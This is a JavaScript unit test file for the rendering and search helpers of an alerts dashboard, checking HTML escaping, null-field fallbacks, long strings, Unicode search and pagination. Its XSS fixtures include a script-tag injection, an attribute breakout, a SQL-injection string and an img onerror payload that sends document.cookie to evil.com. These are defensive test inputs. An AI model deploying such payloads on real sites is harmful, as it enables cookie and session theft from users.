/**
 * Frontend Edge Cases & Security Unit Tests (Phase 7.5.4)
 *
 * Verifies:
 * 1. XSS payload neutralization in rendered alert cards and detail modal text.
 * 2. Missing optional fields (null session_id, null attack_type, null scores).
 * 3. Extreme string lengths (500+ char titles, 2500+ char descriptions).
 * 4. Pagination math boundary conditions and out-of-range pages.
 * 5. Search query edge cases (regex special characters, unicode, emojis).
 * 6. Summary metric parser resilience against malformed inputs.
 *
 * Uses Node.js native test runner (node:test) and assert (node:assert).
 */

const { test, describe } = require("node:test");
const assert = require("node:assert");

const {
    escapeHTML,
    formatTimestamp,
    formatScorePercent,
    getSeverityBadgeHTML,
    getSubsystemBadgeHTML,
    getStatusBadgeHTML,
    calculatePaginationSlice,
    filterAlertsClientSide,
    parseAlertsSummary,
    renderAlertItemHTML
} = require("../frontend/static/js/alerts.js");

describe("Phase 7.5.4 Alerts UI Edge Cases & Security Tests", () => {
    describe("1. XSS Injection Resilience", () => {
        test("neutralizes dangerous script tags in alert fields", () => {
            const maliciousAlert = {
                id: 999,
                alert_id: "alt_det_xss01",
                timestamp: "2026-11-24T12:00:00",
                source_subsystem: "DETECTION",
                severity: "CRITICAL",
                title: '<script>alert("XSS Vulnerability")</script>',
                description: '<img src=x onerror="fetch(\'http://evil.com/\'+document.cookie)">',
                attack_type: '"><script>alert(1)</script>',
                session_id: "det_sess_<evil>",
                is_read: 0,
                resolved: 0
            };

            const html = renderAlertItemHTML(maliciousAlert);

            // Raw unescaped tags MUST NOT be present
            assert.strictEqual(html.includes("<script>"), false, "Raw <script> tag must be escaped");
            assert.strictEqual(html.includes("</script>"), false, "Raw </script> tag must be escaped");
            assert.strictEqual(html.includes('<img src=x onerror='), false, "Raw <img> payload must be escaped");
            assert.strictEqual(html.includes('"><script>'), false, "Attribute breakout must be neutralized");

            // Escaped entities MUST be present
            assert.ok(html.includes("&lt;script&gt;"));
            assert.ok(html.includes("&lt;img src=x"));
        });

        test("escapes SQL injection and quote injection characters in all text outputs", () => {
            const alertWithQuotes = {
                id: 1000,
                alert_id: "alt_det_sqli01",
                title: "Attack ' OR '1'='1; --",
                description: 'Payload with "double quotes" & \'single quotes\' and <brackets>',
                source_subsystem: "SYSTEM",
                severity: "INFO",
                attack_type: "N/A",
                is_read: 1
            };

            const html = renderAlertItemHTML(alertWithQuotes);
            assert.ok(html.includes("&#039; OR &#039;1&#039;=&#039;1; --"));
            assert.ok(html.includes("&quot;double quotes&quot;"));
            assert.ok(html.includes("&amp;"));
            assert.ok(html.includes("&lt;brackets&gt;"));
        });
    });

    describe("2. Missing Optional Fields & Null Robustness", () => {
        test("gracefully renders alert with null optional fields without NaN or undefined", () => {
            const barebonesAlert = {
                id: 101,
                alert_id: "alt_fc_bare",
                source_subsystem: "FORECASTING",
                severity: "WARNING",
                title: null,
                description: null,
                attack_type: null,
                session_id: null,
                model_decision_score: null,
                threshold: null,
                timestamp: null,
                is_read: 0
            };

            const html = renderAlertItemHTML(barebonesAlert);

            // Must use sensible fallbacks
            assert.ok(html.includes("Security Notification"), "Null title should use default");
            assert.ok(html.includes("No description provided"), "Null description should use default");
            assert.ok(html.includes("🕒 --"), "Null timestamp should format as --");
            assert.strictEqual(html.includes("undefined"), false, "Must not contain literal 'undefined'");
            assert.strictEqual(html.includes("NaN"), false, "Must not contain literal 'NaN'");
            assert.strictEqual(html.includes("null"), false, "Must not contain literal 'null'");
        });

        test("handles completely malformed or non-object alert gracefully", () => {
            assert.strictEqual(renderAlertItemHTML(null), "");
            assert.strictEqual(renderAlertItemHTML(undefined), "");
            assert.strictEqual(renderAlertItemHTML("string"), "");
            assert.strictEqual(renderAlertItemHTML(42), "");
        });
    });

    describe("3. Extreme String Lengths", () => {
        test("handles very long titles and descriptions without throwing", () => {
            const longTitle = "A".repeat(500);
            const longDesc = "B".repeat(2500);

            const giantAlert = {
                id: 102,
                alert_id: "alt_det_giant",
                source_subsystem: "DETECTION",
                severity: "CRITICAL",
                title: longTitle,
                description: longDesc,
                attack_type: "DDoS",
                is_read: 0
            };

            const html = renderAlertItemHTML(giantAlert);
            assert.ok(html.includes(longTitle));
            assert.ok(html.includes(longDesc));
        });
    });

    describe("4. Search Query Special Characters & Unicode", () => {
        const records = [
            { alert_id: "alt_1", title: "PortScan [SYN] (Port 80/443)", description: "Scan detected on 192.168.1.1?yes", attack_type: "PortScan" },
            { alert_id: "alt_2", title: "DDoS Attack: UDP Flood + Amplification", description: "Rate $100% exceeded", attack_type: "DDoS" },
            { alert_id: "alt_3", title: "Infiltration Event 🚨 (CVE-2026-9999)", description: "Threat detected: Über-Access", attack_type: "Infiltration" }
        ];

        test("handles regex special characters in search query without throwing syntax errors", () => {
            const specialQueries = ["[SYN]", "80/443", "$100%", "CVE-2026", "(Port", "UDP Flood +"];
            for (const q of specialQueries) {
                assert.doesNotThrow(() => {
                    const res = filterAlertsClientSide(records, q);
                    assert.ok(Array.isArray(res));
                }, `Query '${q}' should not throw Regex error`);
            }
        });

        test("matches unicode characters and emojis in search", () => {
            const emojiRes = filterAlertsClientSide(records, "🚨");
            assert.strictEqual(emojiRes.length, 1);
            assert.strictEqual(emojiRes[0].alert_id, "alt_3");

            const umlautRes = filterAlertsClientSide(records, "über");
            assert.strictEqual(umlautRes.length, 1);
            assert.strictEqual(umlautRes[0].alert_id, "alt_3");
        });
    });

    describe("5. Pagination Slicing Edge Cases", () => {
        test("handles page beyond total pages cleanly", () => {
            const slice = calculatePaginationSlice(10, 20, 35);
            assert.strictEqual(slice.page, 10);
            assert.strictEqual(slice.totalPages, 2);
            assert.strictEqual(slice.totalRecords, 35);
            // startIndex is (10-1)*20 + 1 = 181, endIndex is min(200, 35) = 35
            assert.strictEqual(slice.endIndex, 35);
        });

        test("handles huge total records without precision loss", () => {
            const slice = calculatePaginationSlice(5, 50, 1000000);
            assert.strictEqual(slice.totalPages, 20000);
            assert.strictEqual(slice.startIndex, 201);
            assert.strictEqual(slice.endIndex, 250);
        });
    });

    describe("6. Summary Parser Malformed Input Resilience", () => {
        test("handles missing or corrupted unread counts safely", () => {
            const badCounts = { unread_count: "corrupted", critical_unread: null, warning_unread: undefined };
            const summary = parseAlertsSummary([], badCounts, "invalid_total");
            assert.strictEqual(summary.unreadAlerts, 0);
            assert.strictEqual(summary.criticalAlerts, 0);
            assert.strictEqual(summary.warningAlerts, 0);
            assert.strictEqual(summary.totalAlerts, 0);
        });
    });
});
